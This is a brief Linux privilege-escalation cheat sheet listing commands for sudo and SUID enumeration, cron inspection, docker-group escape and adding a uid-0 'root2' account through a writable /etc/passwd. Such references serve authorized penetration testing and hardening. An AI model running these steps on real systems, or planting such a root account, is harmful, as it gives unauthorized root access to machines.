# Linux Privilege Escalation Reference
Tags: privilege escalation, Linux, sudo, SUID, cron, docker escape, GTFOBins, privesc

## sudo
- `sudo -l` (look for NOPASSWD entries)

## SUID
- `find / -perm -4000 2>/dev/null`

## Writable /etc/passwd
- `openssl passwd -1 newpass` → append `root2:HASH:0:0:root:/root:/bin/bash`

## Cron Jobs
- `cat /etc/crontab`; `ls -la /etc/cron.*`

## Docker Escape
- `id` (check if in docker group); `mount /dev/sda1 /mnt`

## GTFOBins
- Check each SUID/sudo binary at gtfobins.github.io
